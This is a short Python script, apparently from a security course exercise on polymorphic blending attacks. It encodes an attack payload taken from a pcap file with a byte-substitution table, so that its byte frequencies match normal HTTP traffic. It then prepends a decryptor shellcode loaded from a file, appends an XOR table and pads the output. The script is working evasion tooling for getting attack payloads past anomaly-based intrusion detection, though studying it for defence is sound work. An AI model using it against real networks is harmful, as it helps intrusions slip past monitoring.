import struct
from collections import Counter
from substitution import *
from padding import *

ARTIFICIAL_PATH = "http_artificial_profile.pcap"
ATTACKBODY_PATH = "rbreese3.pcap"  # replace with your file

if __name__ == '__main__':
    attack_payload_bytes = getAttackBodyPayload(ATTACKBODY_PATH)
    artificial_payload_bytes = getArtificialPayload(ARTIFICIAL_PATH)
    artificial_payload = artificial_payload_bytes.decode("utf8")
    attack_payload = attack_payload_bytes.decode("utf8")
    
    # Generate substitution table based on byte frequency in file
    substitution_table = getSubstitutionTable(artificial_payload, attack_payload)

    # Substitution table will be used to encrypt attack body and generate corresponding
    # xor_table which will be used to decrypt the attack body
    (xor_table, adjusted_attack_body) = substitute(attack_payload, substitution_table)

    # Ensure xor_table is a multiple of 4 bytes
    while len(xor_table) < 128:
        xor_table.append(0)

    # Ensure adjusted_attack_body is a multiple of 4 bytes
    while len(adjusted_attack_body) < 128:
        adjusted_attack_body.append(0)

    # Read in decryptor binary to append at the start of payload
    with open("shellcode.bin", mode='rb') as file:
        shellcode_content = file.read()

    # Convert shellcode content to bytearray
    b_list = bytearray(shellcode_content)

    # Raw payload will be constructed by encrypted attack body and xor_table
    raw_payload = b_list + bytearray(adjusted_attack_body) + bytearray(xor_table)

    # Ensure raw_payload has enough length
    while len(raw_payload) < len(artificial_payload):
        raw_payload = padding(artificial_payload, raw_payload)

    # Write prepared payload to Output file
    with open("output", "wb") as result_file:
        result_file.write(raw_payload)
    
    # Write payload.bin
    with open("payload.bin", "wb") as payload_file:
        payload_file.write(bytearray(adjusted_attack_body + xor_table))



